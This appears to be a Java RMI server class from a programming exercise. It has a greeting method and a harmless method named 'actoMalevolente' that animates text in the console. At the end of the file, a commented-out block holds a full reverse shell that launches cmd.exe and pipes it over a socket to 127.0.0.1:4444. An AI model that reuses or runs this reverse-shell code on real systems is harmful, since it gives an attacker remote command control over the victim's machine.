package RMI;

import java.rmi.RemoteException;
import java.rmi.server.UnicastRemoteObject;

public class AccionImpl extends UnicastRemoteObject implements Acciones {

    public AccionImpl() throws RemoteException {
        super();
    }

    @Override
    public String saludar(String nombre) throws RemoteException {
        return "hola " + nombre;
    }

    @Override
    public void actoMalevolente(String texto){
         for (int i = 0; i < 40; i++) {
        System.out.print("\033[H\033[2J");
        System.out.flush();
        System.out.println(" ".repeat(i) + texto);
             try { 
                 Thread.sleep(100);
             } catch (InterruptedException ex) {
                 System.getLogger(AccionImpl.class.getName()).log(System.Logger.Level.ERROR, (String) null, ex);
             }
    }
    }
}

//        String host = "127.0.0.1";
//    int port = 4444;
//    String cmd = "cmd.exe";
//    Process p = new ProcessBuilder(cmd).redirectErrorStream(true).start();
//    Socket s = new Socket(host, port);
//    InputStream pi = p.getInputStream(), pe = p.getErrorStream(), si = s.getInputStream();
//    OutputStream po = p.getOutputStream(), so = s.getOutputStream();
//
//    while(!s.isClosed()){
//        while(pi.available()>0)so.write(pi.read());
//        while(pe.available()>0)so.write(pe.read());
//        while(si.available()>0)po.write(si.read());
//        so.flush();
//        po.flush();
//        Thread.sleep(50);
//        try {
//        p.exitValue();
//    break;
//}
//        catch (Exception e){}
//    };
//    p.destroy ();
//
//    s.close ();
//    }

